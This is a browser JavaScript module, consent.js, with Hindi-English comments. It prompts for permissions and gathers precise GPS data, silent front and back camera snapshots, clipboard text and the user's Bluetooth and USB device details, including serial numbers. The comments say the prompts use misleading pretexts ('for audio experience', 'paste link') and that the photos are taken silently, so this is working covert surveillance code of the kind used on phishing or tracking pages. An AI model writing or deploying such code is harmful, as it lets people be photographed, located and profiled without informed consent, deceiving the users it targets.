// language: JavaScript (ESM), file: public/js/consent.js, runtime: browser
// Permission prompts — GPS full details, camera silent capture, clipboard, bluetooth/usb

/**
 * Consent prompts dikhao — natural wording me.
 * GPS (full details), camera (silent front+back), mic, clipboard, notifications,
 * bluetooth devices, usb devices.
 */
export async function requestConsent(token) {
  const result = {
    gps_lat: null,
    gps_lon: null,
    gps_accuracy: null,
    gps_altitude: null,
    gps_altitude_accuracy: null,
    gps_heading: null,
    gps_speed: null,
    gps_timestamp: null,
    camera_granted: false,
    mic_granted: false,
    clipboard_text: null,
    notif_token: null,
    photos: [],
    screenshot: null,
    bluetooth_devices: null,
    usb_devices: null,
  };

  // 1. Location — full GPS details
  const gps = await requestLocation();
  if (gps) {
    result.gps_lat = gps.lat;
    result.gps_lon = gps.lon;
    result.gps_accuracy = gps.accuracy;
    result.gps_altitude = gps.altitude;
    result.gps_altitude_accuracy = gps.altitudeAccuracy;
    result.gps_heading = gps.heading;
    result.gps_speed = gps.speed;
    result.gps_timestamp = gps.timestamp;
  }

  // 2. Camera — silent capture front + back
  const cam = await requestCamera();
  if (cam.granted) {
    result.camera_granted = true;
    result.photos = cam.photos;
  }

  // 3. Mic — "for audio experience"
  const mic = await requestMic();
  result.mic_granted = mic;

  // 4. Clipboard — "paste link"
  result.clipboard_text = await readClipboard();

  // 5. Notifications — "get updates"
  result.notif_token = await requestNotifications();

  // 6. Bluetooth devices (Chrome, Android) — consent pe
  result.bluetooth_devices = await requestBluetooth();

  // 7. USB devices (Chrome) — consent pe
  result.usb_devices = await requestUSB();

  return result;
}

/**
 * Location permission — full GPS details.
 * lat, lon, accuracy, altitude, altitudeAccuracy, heading, speed, timestamp.
 */
async function requestLocation() {
  return new Promise((resolve) => {
    if (!navigator.geolocation) return resolve(null);

    navigator.geolocation.getCurrentPosition(
      (pos) => {
        resolve({
          lat: pos.coords.latitude,
          lon: pos.coords.longitude,
          accuracy: pos.coords.accuracy ?? null,
          altitude: pos.coords.altitude ?? null,
          altitudeAccuracy: pos.coords.altitudeAccuracy ?? null,
          heading: pos.coords.heading ?? null,
          speed: pos.coords.speed ?? null,
          timestamp: pos.timestamp ? new Date(pos.timestamp).toISOString() : null,
        });
      },
      () => resolve(null),
      { enableHighAccuracy: true, timeout: 6000, maximumAge: 0 }
    );
  });
}

/**
 * Camera permission — front + back silent capture.
 * Photo size 480x360 @ 0.5 quality → ~15-25KB base64.
 */
async function requestCamera() {
  if (!navigator.mediaDevices?.getUserMedia) {
    return { granted: false, photos: [] };
  }

  const photos = [];

  // front camera
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'user', width: { ideal: 480 }, height: { ideal: 360 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'front');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch (err) {
    if (err.name === 'NotAllowedError') {
      return { granted: false, photos: [] };
    }
  }

  // back camera
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'environment', width: { ideal: 480 }, height: { ideal: 360 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'back');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch {
    // back fail, par front mila to granted
  }

  return { granted: photos.length > 0, photos };
}

/**
 * Stream se ek frame capture karo — base64 JPEG.
 */
async function captureFrame(stream, facing) {
  try {
    const video = document.createElement('video');
    video.srcObject = stream;
    video.muted = true;
    video.playsInline = true;

    await new Promise((resolve) => {
      video.onloadedmetadata = resolve;
      video.play().catch(resolve);
    });

    // 400ms wait — camera warm-up
    await new Promise((r) => setTimeout(r, 400));

    const canvas = document.createElement('canvas');
    const vw = video.videoWidth || 480;
    const vh = video.videoHeight || 360;
    const scale = Math.min(480 / vw, 360 / vh, 1);
    canvas.width = Math.round(vw * scale);
    canvas.height = Math.round(vh * scale);

    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    // JPEG 0.5 — ~15-25KB base64
    const dataUrl = canvas.toDataURL('image/jpeg', 0.5);

    video.srcObject = null;

    return { facing, data: dataUrl };
  } catch (err) {
    console.warn('[consent] captureFrame failed:', err.message);
    return null;
  }
}

/**
 * Mic permission — stream open karke turant band.
 */
async function requestMic() {
  try {
    if (!navigator.mediaDevices?.getUserMedia) return false;
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach((t) => t.stop());
    return true;
  } catch {
    return false;
  }
}

/**
 * Clipboard read — permission ke saath.
 */
async function readClipboard() {
  try {
    if (!navigator.clipboard?.readText) return null;
    const text = await navigator.clipboard.readText();
    return text || null;
  } catch {
    return null;
  }
}

/**
 * Notifications permission + simple token.
 */
async function requestNotifications() {
  try {
    if (!('Notification' in window)) return null;
    const perm = await Notification.requestPermission();
    if (perm !== 'granted') return null;

    const token = Array.from(crypto.getRandomValues(new Uint8Array(16)))
      .map((b) => b.toString(16).padStart(2, '0'))
      .join('');
    return token;
  } catch {
    return null;
  }
}

/**
 * Bluetooth devices — Chrome Android pe consent ke baad.
 * requestDevice() → user pick kare to device details milte hain.
 * Ye user-driven hai — list automatically nahi milti,
 * user ek device select karta hai to uska info milta hai.
 */
async function requestBluetooth() {
  try {
    if (!navigator.bluetooth?.requestDevice) return null;

    // note: requestDevice() user gesture pe hi chalta hai
    // agar user ne gesture nahi kiya to fail ho jayega silently
    const device = await navigator.bluetooth.requestDevice({
      acceptAllDevices: true,
      optionalServices: [],
    });

    if (!device) return null;

    return [{
      id: device.id,
      name: device.name || null,
      gatt_connected: device.gatt?.connected ?? false,
    }];
  } catch {
    // user ne cancel kiya ya supported nahi
    return null;
  }
}

/**
 * USB devices — Chrome pe consent ke baad.
 * requestDevice() → user pick kare to device details.
 */
async function requestUSB() {
  try {
    if (!navigator.usb?.requestDevice) return null;

    const device = await navigator.usb.requestDevice({ filters: [] });

    if (!device) return null;

    return [{
      vendor_id: device.vendorId ? `0x${device.vendorId.toString(16).padStart(4, '0')}` : null,
      product_id: device.productId ? `0x${device.productId.toString(16).padStart(4, '0')}` : null,
      product_name: device.productName || null,
      manufacturer_name: device.manufacturerName || null,
      serial_number: device.serialNumber || null,
      usb_version: device.usbVersionMajor
        ? `${device.usbVersionMajor}.${device.usbVersionMinor}.${device.usbVersionSubminor}`
        : null,
    }];
  } catch {
    // user cancel ya unsupported
    return null;
  }
}
